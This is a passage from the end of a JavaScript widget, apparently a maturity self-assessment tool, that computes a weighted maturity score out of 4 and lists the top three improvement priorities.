  const ranked=D.map((d,i)=>({n:d[0],p:d[1]*Math.max(0,3-lv[i])/d[2]})).filter(r=>r.p>0).sort((a,b)=>b.p-a.p).slice(0,3);
  const o=el.querySelector('[data-o="r"]');o.className="trires "+(overall<1.5?"bad":overall<2.5?"mid":"ok");
  o.innerHTML=`<b>Weighted maturity ${overall.toFixed(2)} / 4.</b> ${ranked.length?"Next: "+ranked.map(r=>`${r.n} (priority ${r.p.toFixed(1)})`).join(", ")+".":"At or above level 3 everywhere: optimise."}`;};
 el.addEventListener("input",draw);draw();
};
})();
